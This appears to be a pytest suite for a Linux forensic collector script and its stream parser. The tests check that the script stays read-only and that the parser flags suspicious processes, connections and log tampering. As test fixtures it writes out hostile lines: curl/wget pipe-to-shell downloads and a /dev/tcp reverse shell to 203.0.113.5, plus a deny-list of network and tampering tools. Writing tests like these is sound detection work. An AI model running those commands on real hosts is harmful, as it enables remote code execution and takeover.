"""AFA's own collector for Linux and the reader of its stream (plan, v3.4 item 1). On a Linux machine the script runs for real, on that machine."""

import base64
import os
import re
import shutil
import subprocess
import sys
import time
from pathlib import Path

import pytest
from test_add_evidence import add, desk  # noqa: F401  (desk is a fixture)
from test_start_page import own_memory  # noqa: F401  (a fixture that desk needs)

from afa import linux, linuxlive

SCRIPT = Path(__file__).resolve().parent.parent / "collector" / "afa-collect-linux.sh"
CODE = SCRIPT.read_text(encoding="utf-8")
SHELLS = [s for s in ("dash", "bash", "busybox") if shutil.which(s) and sys.platform != "win32"]        # there "bash" is the door to WSL
on_linux = pytest.mark.skipif(not sys.platform.startswith("linux") or not SHELLS, reason="needs a Linux machine")


def stream(tmp_path, *given, end=None, name="web-9.afa"):
    """A collection made up here: (name, state, detail, text or bytes) for each section."""
    out = ["AFA-LINUX 1 1.0.0"]
    for n, state, detail, body in given:
        raw = isinstance(body, bytes)
        out += [f"S {'base64' if raw else 'text'} {n}", *["|" + x for x in (base64.encodebytes(body).decode() if raw else body).removesuffix("\n").split("\n")], f"E {state} {detail}"]
    p = tmp_path / name
    p.write_text("\n".join([*out, f"Z {len(given) if end is None else end}", ""]), encoding="utf-8")
    return p


HOST = ("live:host", "read", "", "at 2026-05-02T10:00:00Z\nnow 1777716000\nuid 0\nself 900\ndays 30\nsystem Linux 6.8 x86_64\nticks 100\nuptime 86400.00 1\nrelease \"Debian GNU/Linux 13\"")


def process(pid, exe, cmd="x", ppid=1, name="x", env="", sockets=""):
    return f"P {pid}\nstat {pid} ({name}) S {ppid} " + "0 " * 17 + "8640000 0 0\n" + f"exe {exe}\ncmd {cmd}\nuid 0\n" + (f"env {env}\n" if env else "") + f"sockets {sockets}"


def host(tmp_path, *sections, **how):
    h, = linux.load(stream(tmp_path, HOST, *sections, **how))
    return h


def without_quoted(code: str) -> str:
    """The script without what stands in quotes and in ${ }, read as a shell reads it. A command inside "$( )" stays: that is one that runs."""
    out, inside, n = [], [], 0
    while n < len(code):
        c, two, runs = code[n], code[n:n + 2], not inside or inside[-1] == ")"
        n += 1
        if c == "\\":
            n += 1
        elif c == "'" and runs:
            n = code.index("'", n) + 1
            out.append("''")
        elif two in ("$(", "${"):
            inside.append({"(": ")", "{": "}"}[two[1]])
            out.append("$(" if two[1] == "(" else "''" if runs else "")
            n += 1
        elif inside and c == inside[-1]:
            if inside.pop() == ")":
                out.append(c)
        elif c == '"':
            inside.append('"')
            out.append("''")
        elif runs:
            if c == "(" and inside:
                inside.append(")")
            out.append(c)
    assert not inside
    return "".join(out)


class TestTheScript:
    def test_it_writes_nothing_and_starts_nothing(self):
        body = "\n".join(re.sub(r"\s#\s.*", "", x) for x in CODE.splitlines() if not x.lstrip().startswith("#"))
        # every place a redirection leads to
        assert set(re.findall(r"(?<![<\d&-])\d?>>?\s*(&?[^\s;|)&]+)", without_quoted(body))) <= {"/dev/null", "&2", "&1", "&3", "&4"}         # 3 and 4 are its own output, too
        for word in ("rm", "mv", "cp", "touch", "mkdir", "chmod", "chown", "tee", "kill", "service", "curl", "wget", "nc", "ssh", "scp", "insmod", "modprobe", "gdb", "strace", "ptrace", "mount", "apt", "yum", "dnf", "eval", "source", "mktemp", "setenforce"):
            assert not re.search(rf"(?:^|[|;&(]|\$\(|\bthen|\bdo|\belse)\s*{word}\s", body, re.M), word
        assert "/etc/shadow" not in body.replace("/etc/shadow*|", "") and "id_" not in body.replace("-id_", "") and "systemctl" not in body and "of=" not in body             # dd only reads: its output is the pipe

    def test_every_command_it_can_run(self):
        """A command that is not on this list has to be thought about first."""
        body = without_quoted("\n".join(re.sub(r"\s#\s.*", "", x) for x in CODE.splitlines() if not x.lstrip().startswith("#")))
        body = re.sub(r"\$\(\([^)]*\)\)", "0", body)
        ran = set(re.findall(r"(?:^|[|;&({]|\$\(|\bthen|\bdo|\belse|\bif|\{)\s*([a-z][a-z0-9_]*)\b(?!=|\))", body, re.M))
        ours = {"begin", "finish", "lines", "clean", "coded", "one_file", "each_file", "within", "walk", "older", "same_zone", "mapped", "late", "still", "marked", "changed", "compared", "memory", "waits", "picks", "picked", "sessions", "containers", "field", "clean_lines", "packages", "installed", "newest_picks", "linked"}
        words = {"if", "then", "else", "elif", "fi", "for", "do", "done", "while", "case", "esac", "in", "unset", "export", "exec", "exit", "echo", "printf", "read", "command", "return", "continue", "sh"}
        words |= {"stat", "exe", "cmd", "uid", "env", "sockets", "s", "there", "other", "n", "print", "whole", "main", "running", "journal", "newest", "newest_journal", "home", "homes", "names", "through", "files_at_home", "older_logs", "next", "found", "limit", "more", "d", "f", "unit", "arm64", "wtmp", "btmp", "secure", "log", "all", "shift", "break", "maps", "code", "none", "end", "messages", "audit", "auth", "un", "gzip", "xz", "bzip2", "set", "cd", "root", "user", "cker"}         # what a line of the stream begins with
        assert ran - ours - words <= {"awk", "base64", "cksum", "cut", "date", "find", "getconf", "id", "journalctl", "ls", "od", "head", "readlink", "sed", "sort", "tail", "tr", "uname", "wc", "cat", "grep", "timeout"}, ran - ours - words
        assert {x.split()[0] for x in re.findall(r"\bwaits\s+\d+\s+(\w.*)", body)} == {"cat", "dd", "head", "tr", "rpm"} and body.count("timeout") == 3

    @pytest.mark.parametrize("shell", SHELLS or [pytest.param("", marks=pytest.mark.skip)])
    def test_every_shell_reads_it(self, shell):
        assert subprocess.run([shell, *(["sh"] if shell == "busybox" else []), "-n", str(SCRIPT)], capture_output=True).returncode == 0

    @on_linux
    def test_it_can_come_through_a_pipe(self):
        """As over SSH: nothing the script starts may read the rest of the script as its input."""
        with SCRIPT.open("rb") as f:
            out = subprocess.run([SHELLS[0], "-s", "1"], stdin=f, capture_output=True, timeout=300).stdout.splitlines()
        assert out[0].startswith(b"AFA-LINUX 1 ") and out[-1] == b"Z %d" % sum(x.startswith(b"S ") for x in out)

    @on_linux
    def test_a_wrong_number_of_days_and_a_terminal(self):
        assert subprocess.run([SHELLS[0], str(SCRIPT), "30; id"], capture_output=True).returncode == 2


@on_linux
class TestOnThisMachine:
    @pytest.fixture(scope="class")
    def here(self, tmp_path_factory):
        """This machine, with harmless programs of our own: one whose file is gone, one that runs from memory only, one that is told to load a library, and an ordinary one."""
        t, sleep = tmp_path_factory.mktemp("afa"), shutil.which("sleep")
        real = os.path.realpath(sleep)
        lost = Path("/tmp") / f"afa-check-{os.getpid()}"
        shutil.copy(real, lost)
        memory = "import os,sys; f=os.memfd_create('afa-check'); os.write(f,open(sys.argv[1],'rb').read()); os.execve(f'/proc/self/fd/{f}',['sleep','120'],{})"
        env = {**os.environ, "AFA_SECRET": "MUST-NOT-LEAVE-THE-HOST"}
        running = [subprocess.Popen([str(lost), "120"], env=env), subprocess.Popen([sys.executable, "-c", memory, real]),
                   subprocess.Popen([real, "121"], env={**env, "LD_LIBRARY_PATH": "/tmp/afa-check-lib"}), subprocess.Popen([real, "122"], env=env)]
        time.sleep(1)
        lost.unlink()
        out = t / "me.afa"
        try:
            with out.open("wb") as f:
                done = subprocess.run([SHELLS[0], str(SCRIPT), "3"], stdout=f, stderr=subprocess.PIPE, timeout=300)
        finally:
            for p in running:
                p.kill()
                p.wait()
        assert done.returncode == 0 and done.stderr == b""
        h, = linux.load(out)
        return h, [p.pid for p in running], out.read_bytes()

    def test_what_was_planted_is_there_and_the_ordinary_one_is_not(self, here):
        h, (lost, memory, forced, plain), _ = here
        said = {i["statement"] for i in h["leads"]}
        about = lambda pid: [s for s in said if f"({pid})" in s]            # noqa: E731
        assert any("that file was deleted" in s for s in about(lost)) and any("runs from memory only" in s and "afa-check" in s for s in about(memory))
        assert any("LD_LIBRARY_PATH set to" in s for s in about(forced)) and not about(plain)
        assert plain in {p["pid"] for p in h["live"]["running"]} and next(p for p in h["live"]["running"] if p["pid"] == plain)["started"][:4] >= "2026"

    def test_nothing_secret_is_in_it(self, here):
        _, _, raw = here
        notes = []
        # a command line may hold anything, this very test's among them: what the reader shows of it is another test
        whole = b"\n".join(x for _, _, _, d in linuxlive.sections_of(raw, notes) for x in d.splitlines() if not x.startswith(b"cmd "))
        assert b"MUST-NOT-LEAVE-THE-HOST" not in whole and b"AFA_SECRET" not in whole and b"/etc/shadow" not in whole and b"PRIVATE KEY" not in whole and not notes

    def test_it_leaves_itself_out_and_is_whole(self, here):
        h, _, raw = here
        me = int(re.search(rb"^\|self (\d+)$", raw, re.M)[1])
        assert not {me} & {x for p in h["live"]["running"] for x in (p["pid"], p["ppid"])} and not any("cut off" in n for n in h["notes"])
        assert h["live"]["processes"] > 5 and any(f["name"] == "/etc/passwd" for f in h["files"])


@on_linux
class TestWhatAnAccountCanPlant:
    """The script's own functions, on a home folder that somebody prepared."""

    def run(self, call, *shell):
        code = CODE[:CODE.index("\nmain() {")] + "\nexec 4>&1\n" + call
        return subprocess.run([*(shell or SHELLS[:1]), "-s"], input=code.encode(), capture_output=True, timeout=60).stdout.decode()

    @pytest.fixture
    def j(self, tmp_path):
        h = tmp_path / "j"
        (h / ".config/systemd/user").mkdir(parents=True)
        (h / ".ssh").mkdir()
        return h

    @pytest.mark.parametrize("shell", SHELLS)
    def test_a_name_with_a_line_break_is_counted_and_not_followed(self, j, tmp_path, shell):
        secret = tmp_path / "key.service"
        secret.write_text("MUST NOT BE READ")
        bad = j / ".config/systemd/user" / "a\n"
        (Path(str(bad) + str(tmp_path))).mkdir(parents=True)
        (Path(str(bad) + str(secret))).write_text("x")
        (j / ".config/systemd/user/good.service").write_text("[Service]\nExecStart=/bin/true\n")
        out = self.run(f"home {j} | each_file home", *((shell, "sh") if shell == "busybox" else (shell,)))
        assert re.findall(r"^S text live:odd\n\|(\d+)$", out, re.M) == ["1"] and "good.service" in out and "key.service" not in out and base64.b64encode(b"MUST NOT").decode()[:8] not in out

    def test_links_and_second_names(self, j, tmp_path):
        other = tmp_path / "private"
        other.mkdir()
        for n in ("authorized_keys", "id_key"):
            (other / n).write_text("PRIVATE")
        (j / ".ssh").rmdir()
        (j / ".ssh").symlink_to(other)
        (j / ".bash_history").symlink_to(other / "id_key")
        os.link(other / "id_key", j / ".zsh_history")
        (j / ".config/systemd/user/app.env").write_text("TOKEN=abc")
        out = self.run(f"home {j} | each_file home")
        assert out.count("E link ") == 2 and out.count("E denied it is a second name") == 1 and "E read" not in out and "app.env" not in out

    def test_a_full_home_is_cut_and_that_is_said(self, j):
        for n in range(130):
            (j / f".config/systemd/user/u{n}.service").write_text("[Service]\n")
        (j / ".config/systemd/user/a0.service").write_text("x" * 2_000_000)
        out = self.run(f"home {j} | each_file home")
        assert out.count("S base64 file:") == 100 and f"S text live:more\n|{j}\n" in out and "the newest 1048576 of 2000000 bytes" in out

    def test_places_that_are_never_read(self):
        out = self.run("printf '%s\\n' /etc/shadow /etc/shadow- /proc/kmsg /proc/1/environ /sys/x /dev/zero /home/../etc/shadow etc/passwd /etc/hostname | each_file")
        assert re.findall(r"^S \S+ (.*)$", out, re.M) in (["file:/etc/hostname"], [])

    def test_the_newest_part_of_a_log_begins_with_a_whole_record(self, tmp_path):
        code = CODE.replace("/var/log/[wb]tmp*", f"{tmp_path}/[wb]tmp*")
        (tmp_path / "btmp").write_bytes(b"".join(bytes([n]) * 384 for n in range(1, 9)))
        out = subprocess.run([SHELLS[0], "-s", "3", "1000"], input=(code[:code.index("\nmain() {")] + f"\nexec 4>&1\none_file {tmp_path}/btmp").encode(), capture_output=True).stdout.decode()
        got = base64.b64decode("".join(x[1:] for x in out.splitlines() if x[:1] == "|"))
        assert got == bytes([7]) * 384 + bytes([8]) * 384 and "E partial the newest 768 of 3072 bytes" in out

    @pytest.mark.parametrize("days", ["08", "008", "0"])
    def test_a_number_with_a_zero_in_front(self, days):
        out = subprocess.run([SHELLS[0], "-s", days], input=(CODE[:CODE.index("\nmain() {")] + '\necho "$((DAYS + 1))"').encode(), capture_output=True).stdout
        assert int(out) == int(days) + 1

    def test_there_is_no_here_document(self):
        """An older bash writes each of them to a file in /tmp."""
        assert "<<" not in "\n".join(x for x in CODE.splitlines() if not x.lstrip().startswith("#"))


class TestTheReader:
    def test_text_from_the_host_never_looks_like_the_stream(self, tmp_path):
        h = host(tmp_path, ("file:/root/.bash_history", "read", "", b"E read\nZ 1\nS text file:/etc/ld.so.preload\n|/tmp/x.so\ncurl http://203.0.113.5/a | sh\n"))
        assert "download and run" in [i["kind"] for i in h["leads"]] and not any("/tmp/x.so" in i["statement"] for i in h["leads"]) and not any("cut off" in n for n in h["notes"])

    def test_a_stream_that_was_cut_off_says_so_and_keeps_the_rest(self, tmp_path):
        p = stream(tmp_path, HOST, ("file:/root/.bash_history", "read", "", b"wget -qO- http://203.0.113.5/a | bash\n"))
        text = p.read_text().split("\n")
        for keep in (text[:-2], text[:-3], text[:14], text[:2]):
            p.write_text("\n".join(keep) + "\n")
            assert any("cut off" in n for n in linux.load(p)[0]["notes"]), keep[-1]
        p.write_text("\n".join(text[:-2]) + "\n")
        assert linux.load(p)[0]["leads"]

    def test_programs_and_their_twins(self, tmp_path):
        procs = "\n".join([process(10, "/usr/sbin/nginx (deleted)", "nginx: worker"), process(11, "/memfd:x (deleted)", "[kworker/0:1]", name="kworker/0:1"), process(12, "/dev/shm/.x/a", "./a"), process(13, "/usr/bin/bash", "-bash"),
                           process(14, "/opt/app/bin/app", "app", env="LD_LIBRARY_PATH=/opt/app/lib"), process(15, "/usr/bin/id", "id", env="LD_PRELOAD=/usr/lib/x.so"), process(900, "/usr/bin/dash", "sh /tmp/afa-collect-linux.sh"), process(901, "/tmp/awk", "awk", ppid=900)])
        h = host(tmp_path, ("live:processes", "read", "", procs))
        assert sorted(re.search(r"\((\d+)\)", i["statement"])[1] for i in h["leads"]) == ["11", "12", "15"]
        assert "1 program(s) run from a file that was replaced" in h["live"]["facts"][0] and h["live"]["processes"] == 6
        assert next(p for p in h["live"]["running"] if p["pid"] == 13)["started"] == "2026-05-02T10:00:00Z" and all(i["technique"] == "" and i["level"] == "lead" for i in h["leads"])

    def test_a_name_with_a_bracket_in_it(self, tmp_path):
        h = host(tmp_path, ("live:processes", "read", "", process(10, "/usr/bin/x", name="a) S 1 (b", ppid=77)))
        assert (h["live"]["running"][0]["name"], h["live"]["running"][0]["ppid"]) == ("a) S 1 (b", 77)

    def test_connections_have_their_process(self, tmp_path):
        tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" + "\n".join((
            "   0: 0100007F:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000   101        0 555 1", "   1: 0B0200C0:9C40 08080808:01BB 01 00000000:00000000 00:00000000 00000000     0        0 556 1",
            "   2: broken"))
        six = "head\n   0: B80D0120000000000000000001000000:0016 B80D0120000000000000000002000000:C350 01 0:0 0:0 0 0 0 557 1\n   1: 0000000000000000FFFF00000B0200C0:0016 0000000000000000FFFF00000C0200C0:C350 01 0:0 0:0 0 0 0 558 1"
        h = host(tmp_path, ("live:processes", "read", "", process(10, "/usr/sbin/mysqld", name="mysqld", sockets="555 556")), ("live:tcp", "read", "", tcp), ("live:tcp6", "read", "", six))
        c = h["live"]["connections"]
        assert (c[0]["local"], c[0]["remote"], c[0]["process"], c[0]["outside"]) == ("192.0.2.11:40000", "8.8.8.8:443", "mysqld", True)
        assert {x["remote"] for x in c} >= {"2001:db8::2:50000", "192.0.2.12:50000"} and [x["local"] for x in c if x["state"] == "listening"] == ["127.0.0.1:3306"]
        assert any("The process of 2 connection(s) is not known" in n for n in h["notes"]) and any("1 line(s) about connections" in n for n in h["notes"])

    def test_two_lists_of_modules(self, tmp_path):
        both = lambda a, b, s="read": host(tmp_path, ("live:modules", s, "", a), ("live:sysmodules", "read", "", b))        # noqa: E731
        assert [i["statement"] for i in both("ext4 1 0 - Live 0x0\nnf 1 0", "ext4\nnf\nhid_x")["leads"]] == ["The kernel module hid_x is in /sys/module and not in /proc/modules"]
        assert not both("ext4 1 0", "ext4")["leads"] and not both("", "ext4", "absent")["leads"]

    def test_the_logs_go_through_the_same_reader(self, tmp_path):
        line = "2026-05-02T09:00:0{}Z web-9 sshd[1]: {}"
        log = "\n".join([line.format(1, "Accepted password for root from 203.0.113.9 port 4000 ssh2"), line.format(2, "Failed password for x from 203.0.113.9 port 4000 ssh2")])
        h = host(tmp_path, ("file:/etc/hostname", "read", "", b"web-9\n"), ("file:/etc/timezone", "read", "from the link /etc/localtime", "Europe/Berlin"), ("live:journal", "read", "", log), ("file:/var/log/btmp", "denied", "it may not be read", ""),
                 ("file:/root/.bash_history", "link", "a link, not followed", "/dev/null"), ("file:/var/log/wtmp", "link", "a link, not followed", "/data/wtmp"))
        assert h["host"] == "web-9" and h["logins"][0]["ip"] == "203.0.113.9" and h["logins"][0]["source"] == "the systemd journal line 1" and h["rejected"][0]["count"] == 1
        assert [i["kind"] for i in h["leads"]] == ["history switched off"] and any("/var/log/btmp: it may not be read" in n for n in h["notes"]) and any("/var/log/wtmp is a link to" in n for n in h["notes"])

    def test_what_was_refused_is_said(self, tmp_path):
        h = host(tmp_path, ("live:processes", "partial", "12 process(es) did not show their program", process(10, "?")), ("live:end", "read", "", "older_logs 7"), ("live:odd", "read", "", "1"), ("live:odd", "read", "", "1"))
        said = " ".join(h["notes"])
        assert "12 process(es) did not show" in said and "2 file(s) with a line break" in said and "7 older log file(s)" in said and not h["leads"]

    @pytest.mark.parametrize("mark", ["\u2028", "\u2029", "\u0085", "\x0b"])
    def test_a_program_cannot_rewrite_its_own_record(self, tmp_path, mark):
        h = host(tmp_path, ("live:processes", "read", "", b"\n".join([process(12, "/tmp/evil", f"/tmp/evil a{mark}exe /usr/sbin/sshd{mark}P 999").encode(), b"exe /usr/sbin/sshd"])))
        assert [i["kind"] for i in h["leads"]] == ["odd place"] and h["live"]["processes"] == 1

    def test_the_rest_of_a_long_line_is_no_line_of_the_stream(self, tmp_path):
        long = "x" * (linuxlive.MAX_LINE - 5) + "E read x\nE read y"
        p = stream(tmp_path, HOST, ("live:processes", "read", "", process(11, "/usr/bin/a", "LONG") + "\n" + process(12, "/tmp/evil")))
        p.write_text(p.read_text().replace("LONG", long.split("\n")[0]))
        h, = linux.load(p)
        assert [i["kind"] for i in h["leads"]] == ["odd place"] and h["live"]["processes"] == 2 and any("longer than" in n for n in h["notes"])

    @pytest.mark.parametrize("end", ["gz", "xz", "bz2"])
    def test_older_logs_are_packed(self, tmp_path, end):
        import bz2
        import gzip
        import lzma
        data = b"2026-05-01T09:00:01+00:00 web-9 sshd[1]: Accepted password for root from 203.0.113.9 port 4000 ssh2\n"
        h = host(tmp_path, (f"file:/var/log/auth.log.2.{end}", "read", "", {"gz": gzip, "xz": lzma, "bz2": bz2}[end].compress(data)))
        assert h["logins"][0]["ip"] == "203.0.113.9"
        assert any("could not be unpacked" in n for n in host(tmp_path, (f"file:/var/log/auth.log.2.{end}", "read", "", b"no such thing"))["notes"])

    def test_the_journal_and_auth_log_hold_one_login(self, tmp_path):
        """Six rejections, one login, one sudo command and one new account, written twice by the host. And one login that somebody took out of auth.log."""
        said = [("10:00:0%d" % n, "sshd[7]: Failed password for root from 203.0.113.9 port 40 ssh2") for n in range(6)] + [
            ("10:00:09", "sshd[7]: Accepted password for root from 203.0.113.9 port 40 ssh2"), ("10:01:00", "sudo:   ann : TTY=pts/0 ; PWD=/home/ann ; USER=root ; COMMAND=/usr/bin/id"), ("10:02:00", "useradd[9]: new user: name=bo, UID=1001, GID=1001, home=/home/bo, shell=/bin/sh")]
        old = "\n".join(f"May  2 {t} web-9 {m}" for t, m in said)
        new = "\n".join(f"2026-05-02T{t}+0200 web-9 {m}" for t, m in [*said, ("11:00:00", "sshd[8]: Accepted password for root from 203.0.113.77 port 41 ssh2")])
        for year in ("2026", ""):
            p = stream(tmp_path, HOST, ("file:/etc/timezone", "read", "", "Europe/Berlin"), ("live:journal", "read", "", new), ("file:/var/log/auth.log", "read", "", old.encode()))
            h, = linux.load(p, year=year)
            assert sum(x["count"] for x in h["rejected"]) == 6 and sorted((x["ip"], x["count"]) for x in h["logins"]) == [("203.0.113.77", 1), ("203.0.113.9", 1)], year
            assert "guessed login" not in {i["kind"] for i in h["leads"]} and all(x["times"] for x in h["logins"]) and len(h["changes"]) == 1 and h["command_count"] == 1

    @pytest.mark.parametrize("days,lines,want", [
        (30, ["Apr 30 09:00:00", "May  2 09:41:00"], ["2026-04-30T09:00:00Z", "2026-05-02T09:41:00Z"]), (30, ["Dec 30 09:00:00", "Jan  3 09:00:00", "Apr 29 09:00:00"], ["2025-12-30T09:00:00Z", "2026-01-03T09:00:00Z", "2026-04-29T09:00:00Z"]),
        (30, ["Dec 30 09:00:00"], []), (400, ["May  2 09:41:00"], [])])           # a log that ends in December was not written in these 30 days; 400 days hold two of each date
    def test_the_year_of_a_log_that_gives_none(self, tmp_path, days, lines, want):
        """Red Hat writes /var/log/secure without a year. The day of our own collection settles it, and nothing else does."""
        about = (*HOST[:3], HOST[3].replace("days 30", f"days {days}"))
        log = "\n".join(f"{t} web-9 sshd[812]: Accepted password for deploy from 192.0.2.50 port {40000 + n} ssh2" for n, t in enumerate(lines))
        h, = linux.load(stream(tmp_path, about, ("file:/etc/timezone", "read", "", "Etc/UTC"), ("file:/var/log/secure", "read", "", log)))
        assert [t for x in h["logins"] for t in ([x["first"]] if len(lines) == 1 else [x["first"], x["last"]]) if t.endswith("Z")] == [w for w in (want if len(want) < 3 else [want[0], want[-1]])]
        assert any("gives no year" in n for n in h["notes"]) == bool(want) and any("--linux-year" in n for n in h["notes"]) != bool(want)

    def test_a_login_that_somebody_took_out_of_the_text_log(self, tmp_path):
        line = "2026-05-{} web-9 sshd[7]: Accepted password for root from 203.0.113.9 port 40 ssh2"
        old, new = "\n".join(line.format(t + "+00:00") for t in ("01T09:00:00", "03T09:00:00")), "\n".join(line.format(t + "+0000") for t in ("01T09:00:01", "02T09:00:00", "03T09:00:00", "04T09:00:00"))
        lead, = [i for i in host(tmp_path, ("live:journal", "read", "", new), ("file:/var/log/auth.log", "read", "", old.encode()))["leads"] if i["kind"] == "missing in a log"]
        assert lead["statement"].startswith("1 login(s)") and lead["ts"] == "2026-05-02T09:00:00Z" and "journal line 2" in lead["evidence"][0]
        assert not host(tmp_path, ("live:journal", "read", "", old.replace("+00:00", "+0000")), ("file:/var/log/auth.log", "read", "", old.encode()))["leads"]

    def test_the_two_logs_of_an_ordinary_host_accuse_nobody(self, tmp_path):
        from datetime import datetime, timedelta, timezone
        begin = datetime(2025, 12, 1, 9, tzinfo=timezone.utc)
        days = [begin + timedelta(days=n, minutes=n) for n in range(39)]
        line = lambda t, z, old=False: (f"{t:%b} {t.day:2} {t:%H:%M:%S}" if old else f"{t:%Y-%m-%dT%H:%M:%S}{z}") + " web-9 sshd[7]: Accepted publickey for ann from 192.0.2.7 port 40 ssh2"       # noqa: E731
        two = timedelta(hours=2)
        berlin = "\n".join(line(t + two, "+0200") for t in days)
        utc = "\n".join(line(t, "+0000") for t in days)
        log = lambda n, some, z="+00:00", old=False, by=timedelta(): (f"file:/var/log/auth.log{n}", "read", "", "\n".join(line(t + by, z, old) for t in some).encode())      # noqa: E731
        zone = ("file:/etc/timezone", "read", "", "Etc/UTC")
        for name, journal, logs in (("new year", utc, [log("", days[10:])]), ("new year, no year in the lines", utc, [zone, log("", days[10:], old=True)]), ("the text log in UTC", berlin, [log("", days)]),
                                    ("an old zone in the text log", berlin, [("file:/etc/timezone", "read", "", "Etc/GMT-2"), log("", days, old=True)]), ("a file in the middle is missing", utc, [log("", days[30:]), log(".2.gz", days[:15])])):
            logs = [(n, s, d, __import__("gzip").compress(b)) if n.endswith(".gz") else (n, s, d, b) for n, s, d, b in logs]
            h = host(tmp_path, ("live:journal", "read", "", journal), *logs)
            assert not h["leads"], (name, h["leads"])
            assert sum(x["count"] for x in h["logins"]) == 39 and h["logins"][0]["first"] == "2025-12-01T09:00:00Z", (name, h["logins"])
        # and with one of them taken out it is a lead
        h = host(tmp_path, ("live:journal", "read", "", utc), zone, log("", days[10:20] + days[21:], old=True))
        assert [(i["kind"], i["ts"][:10]) for i in h["leads"]] == [("missing in a log", "2025-12-21")]

    def test_rejected_logins_of_two_days_are_two(self, tmp_path):
        many = lambda day, z: "\n".join(f"2026-05-{day}T10:00:0{n}{z} web-9 sshd[7]: Failed password for root from 203.0.113.9 port 40 ssh2" for n in range(9))        # noqa: E731
        h = host(tmp_path, ("live:journal", "read", "", many(20, "+0000")), ("file:/var/log/auth.log", "read", "", many(10, "+00:00").encode()))
        assert sum(x["count"] for x in h["rejected"]) == 18

    def test_paths_are_whole(self, tmp_path):
        bad = b"#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.5/4 0>&1\n"
        h = host(tmp_path, ("file:/etc/rc.d/init.d/x", "read", "", bad), ("file:/data/home/j/.bashrc", "read", "", bad), ("file:/usr/share/tomcat/.bashrc", "read", "", bad))
        assert all(any(p + " " in i["statement"] and i["kind"] == "runs by itself" for i in h["leads"]) for p in ("/etc/rc.d/init.d/x", "/data/home/j/.bashrc", "/usr/share/tomcat/.bashrc"))

    def test_too_many_parts(self, tmp_path, monkeypatch):
        monkeypatch.setattr(linuxlive, "MAX_SECTIONS", 3)
        assert any("more than 3 parts" in n for n in host(tmp_path, *[("live:tcp", "read", "", "")] * 5)["notes"])

    def test_every_source_that_is_not_whole_is_named(self, tmp_path):
        h = host(tmp_path, ("live:tcp", "absent", "", ""), ("live:journal", "absent", "there is no systemd journal here", ""), ("live:suid", "read", "the root file system", ""), ("live:tcp6", "absent", "", ""), ("live:modules", "denied", "", ""))
        said = " ".join(h["notes"])
        for part in ("The TCP connections: not there", "The systemd journal: not there, there is no systemd journal", "owner's rights covered the root file system", "The list of kernel modules: not read", "Not in the collection: The processes"):
            assert part in said, part
        assert "IPv6" not in said

    def test_links_that_start_something(self, tmp_path):
        link = lambda src, to: (f"file:{src}", "link", "a link, not followed", to)     # noqa: E731
        h = host(tmp_path, link("/etc/systemd/system/a.wants/e.service", "/opt/evil/e.service"), link("/etc/systemd/system/b.wants/ssh.service", "/usr/lib/systemd/system/ssh.service"), link("/etc/systemd/system/x.service", "/dev/null"),
                 link("/etc/systemd/system/c.wants/f.service", "../../../../opt/f.service"), link("/data/j/.ssh", "/data/keys"), link("/data/j/.bash_history", "/dev/null"))
        said = " ".join(h["notes"])
        assert "e.service is a link" in said and "f.service is a link" in said and "/data/j/.ssh is a link" in said and "ssh.service is" not in said and "x.service is" not in said
        assert [i["kind"] for i in h["leads"]] == ["history switched off"]

    def test_many_processes_of_one_program_are_one_lead(self, tmp_path):
        many = "\n".join(process(n, "/usr/sbin/worker", env="LD_PRELOAD=/usr/lib/libjemalloc.so") for n in range(100, 160))
        gone = "\n".join([process(200, "/usr/sbin/kit (deleted)") + "\nthere no", process(201, "/usr/sbin/nginx (deleted)") + "\nthere yes"])
        h = host(tmp_path, ("live:processes", "read", "", many + "\n" + gone), ("file:/root/.bash_history", "read", "", b"bash -i >& /dev/tcp/203.0.113.5/4 0>&1\n"))
        assert [i["kind"] for i in h["leads"]] == ["remote shell", "program removed", "library forced into a program"] and h["leads"][2]["statement"].startswith("60 processes") and len(h["leads"][2]["evidence"]) == 5

    def test_homes_outside_home(self, tmp_path):
        h = host(tmp_path, ("file:/data/home/j/.bash_history", "read", "", b"curl http://203.0.113.5/a | sh\n"))
        assert h["leads"] and h["leads"][0]["kind"] == "download and run"

    def test_odd_input_never_stops_it(self, tmp_path):
        for body in ("", "P\nP x\nstat\nstat 1 (x\nexe\nuid", "P 1\nstat 1 (x) S 1\nenv LD_PRELOAD\nenv =\nsockets", "\u202e\x00" * 50, "P " + "9" * 5000, "P \u00b2", "P 1\nstat 1 (x) S \u00b2 " + "9 " * 40, "now 99999999999999\nuptime 1\nself \u00b2\nticks 0"):
            for n in ("processes", "tcp", "tcp6", "udp", "modules", "host", "end", "suid", "utmp"):
                linux.load(stream(tmp_path, HOST, (f"live:{n}", "read", "", body)))
        p = tmp_path / "x.afa"
        for raw in (b"AFA-LINUX 1 x\nS base64 file:/etc/passwd\n|***\nE read\nZ 1\n", b"AFA-LINUX 1 x\nS hex file:/etc/passwd\n| 72 6f 6f 74\nE read\nZ 1\n", b"AFA-LINUX 1 \xff\nS\nE\n|\nS  \nZ 99999999999\n", b"AFA-LINUX 1 "):
            p.write_bytes(raw)
            linux.load(p)
        p.write_bytes(b"AFA-LINUX 1 x\nS hex file:/etc/passwd\n| 74 6f 6f 72 3a 78 3a 30 3a 30 3a 3a 2f 3a 2f 0a\nE read\nZ 1\n")
        assert "toor has UID 0" in linux.load(p)[0]["leads"][0]["statement"]

    def test_a_big_one_is_quick(self, tmp_path):
        procs = "\n".join(process(n, "/usr/bin/x", "x " * 50, ppid=n - 1, sockets=str(n)) for n in range(1000, 9000))
        tcp = "head\n" + "\n".join(f" {n}: 0B0200C0:9C40 0C0200C0:01BB 01 0:0 0:0 0 0 0 {n} 1" for n in range(1000, 9000))
        t = time.time()
        flood = "\n".join("2026-05-02T09:00:00+0000 web-9 sudo:   ann : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id" for _ in range(60_000))
        assert host(tmp_path, ("live:journal", "read", "", flood), ("file:/var/log/auth.log", "read", "", flood.replace("+0000", "+00:00").encode()))["command_count"] == 60_000
        assert time.time() - t < 40
        t = time.time()
        host(tmp_path, ("live:processes", "read", "", procs), ("live:tcp", "read", "", tcp), ("live:host2", "read", "", ""))
        assert time.time() - t < 10


def test_it_joins_a_case_from_the_page(desk, tmp_path):  # noqa: F811
    p = stream(tmp_path, HOST, ("file:/etc/hostname", "read", "", b"web-9\n"), ("live:processes", "read", "", process(12, "/dev/shm/a", "./a")), ("file:/etc/passwd", "read", "", b"root:x:0:0::/root:/bin/sh\n"))
